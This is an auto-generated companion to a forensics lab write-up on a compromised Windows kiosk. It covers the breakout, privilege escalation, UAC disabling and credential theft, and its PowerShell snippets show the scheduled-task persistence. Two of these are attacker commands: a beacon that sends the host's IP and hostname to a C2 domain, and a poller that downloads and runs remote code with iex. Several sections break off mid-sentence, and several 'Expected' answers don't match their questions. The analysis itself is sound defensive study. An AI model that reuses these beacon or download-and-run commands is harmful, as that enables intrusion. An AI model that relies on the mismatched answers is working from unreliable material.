# cyber defenders kioskexpo7 lab

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2732B7A483CA95C4`
> Repository: tim-barc/ctf_writeups
> Original path: writeups/cyber_defenders_kioskexpo7_lab.pdf
> Source: https://github.com/tim-barc/ctf_writeups/blob/0dde10d9fa516621040828b60a2a91584ba07515/writeups/cyber_defenders_kioskexpo7_lab.pdf
> License: not stated
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `registry_analysis`
**Platform:** Unknown
**Difficulty:** 

## Description

KioskExpo7 Lab Platform: CyberDefenders Category: Endpoint Forensics Difficulty: Medium Tools Used: DB Browser for SQLite, Registry Explorer, MFTECmd, Timeline Explorer, PECmd, Notepad++, R-Studio, MFT Explorer Summary: On October 18, 2025, a kiosk device configured in Windows Assigned Access mode was compromised. The threat actor exploited a kiosk breakout technique using a Help button in the Windows dialog to open an unrestricted Edge browser instance. Through this unrestricted browser instance, they downloaded cmd.exe, renamed it to msedge.exe to bypass restrictions, and executed it at 09:08. The threat actor escalated their privileges through retrieving a script named lightpeas.bat via PowerShell, following this they executed the runas command to spawn PowerShell as KioskAdmin, gaining a full administrative PowerShell instance at 09:24. To evade detection, the threat actor disabled U

## Concept

KioskExpo7 Lab Platform: CyberDefenders Category: Endpoint Forensics Difficulty: Medium Tools Used: DB Browser for SQLite, Registry Explorer, MFTECmd, Timeline Explorer, PECmd, Notepad++, R-Studio, MFT Explorer Summary: On October 18, 2025, a kiosk device configured in Windows Assigned Access mode was compromised. The threat actor exploited a kiosk breakout technique using a Help button in the Windows dialog to open an unrestricted Edge browser instance. Through this unrestricted browser instance, they downloaded cmd.exe, renamed it to msedge.exe to bypass restrictions, and executed it at 09:08. The threat actor escalated their privileges through retrieving a script named lightpeas.bat via PowerShell, following this they executed the runas command to spawn PowerShell as KioskAdmin, gaining a full administrative PowerShell instance at 09:24. To evade detection, the threat actor disabled U

## Objective

Reproduce the documented solution for cyber defenders kioskexpo7 lab and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Initial Access
- Execution
- YYYY-MM-DD HH:MM:SS)
- Privilege Escalation

## Tools

file

## Phases

### exploitation: Initial Access

One of the most well-known kiosk breakout techniques involves abusing browser shortcuts (such as Ctrl+O, Ctrl+S, or Ctrl+P) to invoke File Explorer, then clicking the Help button to spawn an unrestricted browser instance. Determining the URL that triggered this escape is crucial for understanding the breakout vector. What is the full URL that was invoked when the threat actor clicked the Help button, allowing them to open a new browser instance outside kiosk restrictions? The described method is

**Expected:** C:\Users\Administrator\Desktop\Start
Here\Artifacts\KioskExpo7_Evidence\C\Users\kiosk\AppData\Local\Micro
soft\Edge\User Data\Default

### analysis: Execution

Windows Assigned Access restricts kiosk users to running a single application. Understanding which executable was configured for the kiosk is essential to identify how the threat actor was initially constrained before the breakout. What is the name of the executable configured to launch at kiosk start? Given the browsing history, it’s safe to assume that msedge.exe is the executable configured to launch at kiosk start. For context, Windows Assigned Access is a feature that locks a device into ru

**Expected:** HKCU\SOFTWARE\Microsoft\Windows\AssignedAccessConfiguration\Profiles
\CurrentProfile\AllowsApps\

### analysis: YYYY-MM-DD HH:MM:SS)

The USN Journal is an NTFS artifact that maintains a record of changes made to the NTFS file system. The creation, deletion, or modification of files or directories are journalised/stored here. Using MFTECmd, we can parse the USN Journal (providing the MFT as well) using the following command: • To view the CSV result, we can use another Eric Zimmerman tool called Timeline Explorer. To look for file renaming activity, we need to first identify the files entry number. Searching for cmd.exe in the

**Expected:** .\MFTECmd.exe -f "`$Extend\`$J"-m "`$MFT" --csv . --csvf usn_out.csv
...
.\PECmd.exe -d "C\Windows\prefetch" --csv . --csvf pre_out.csv

### privilege_escalation: Privilege Escalation

With command-line access established, the threat actor's next objective was privilege escalation. Attackers commonly download enumeration scripts to identify misconfigurations that could elevate their access. Identifying the source of this script helps map the threat actor's infrastructure and TTPs. What is the full URL from which the threat actor downloaded the privilege escalation enumeration script? After going through the users browsing history, MFT, and more, I eventually decided to see if

**Expected:** \APPDATA\Roaming\Microsoft\Windows\PowerShell\PSReadLine\C
onsoleHost_history.txt

### analysis: Defence Evasion

What is the name of the registry value that was set to 0 to disable User Account Control? The main User Account Control (UAC) registry key is located at: • Within this registry key is the EnableLUA DWORD value controls (1=On, 0=Off). Using registry explorer to load this hive, we can see that the threat actor disabled UAC: Answer: EnableLUA Before concluding the attack, the threat actor attempted to cover their tracks by tampering with evidence of commands executed under the KioskAdmin account. I

**Expected:** HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System

### analysis: Credential Access

The privilege escalation script likely discovered credentials stored insecurely in the Windows registry. What is the password for the KioskAdmin account that the threat actor retrieved from the registry? The Winlog registry key, located at: • Contains critical Windows logon, logoff, startup, and shutdown processes. Within this key, there is a value called DefaultPassword which stores the password for a user account, used in conjunction with DefaultUserName and AutoAdminLogon to enable automatic

**Expected:** HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon

### recon: Discovery

One of the scheduled tasks functioned as a beacon, periodically sending system information including the public IP address and hostname to a C2 server. Identifying which public API the script used for IP discovery helps understand the beacon's reconnaissance capabilities. What is the full URL of the public API used by the beacon script to retrieve the system's public IP address? Navigating to the following registry key: • We can see all scheduled tasks on the host. Filtering for those created on

```bash
$ip=(Invoke-RestMethod -Uri
"https://ipinfo.io/json").ip;$h=$env:COMPUTERNAME;iwr
"http://bsxwwdsdsa.dev/ip=$ip&h=$h"
```

**Expected:** HKLM\SOFTWARE\Microsoft\Windows
NT\CurrentVersion\Schedule\TaskCache\Tasks
...
ProgramData\Maintenance

### post_exploitation: Persistence

To maintain persistent access to the compromised kiosk, the threat actor created PowerShell scripts that would be executed by scheduled tasks. Identifying where these scripts were stored helps locate the malicious payloads for further analysis. What is the full folder path where the threat actor created the PowerShell persistence scripts? This was discovered in the previous question, both scripts (alive.ps1 and update.ps1) reside in: • Answer: C:\ProgramData\Maintenance The threat actor configur

**Expected:** C:\ProgramData\Maintenance

### analysis: Command and Control

The second scheduled task implemented a polling mechanism to receive instructions from the C2 server. When the server responded with a specific trigger value, the script would download and execute additional payloads. What is the filename of the script that would be fetched and executed when the C2 server returned "1"? Recall in the discovery section we used R-Studio to parse the MFT and look for resident data in the discovered PowerShell script. If you view the update.ps1 file, we can see it re

```bash
$status=(Invoke-RestMethod
'http://bsxwwdsdsa.dev/status.txt').ToString().Trim()..if ($status -
eq '1') {iex (iwr -useb
'http://file.bsxwwdsdsa.dev/quickupdate.txt')}
```

**Expected:** returned "1"? Recall in the discovery section we used R-Studio to parse the MFT and look for resident data in the discovered PowerShell script.

## Source

- Repository: `tim-barc/ctf_writeups`
- Path: `writeups/cyber_defenders_kioskexpo7_lab.pdf`
- Commit: `0dde10d9fa516621040828b60a2a91584ba07515`
- URL: https://github.com/tim-barc/ctf_writeups/blob/0dde10d9fa516621040828b60a2a91584ba07515/writeups/cyber_defenders_kioskexpo7_lab.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
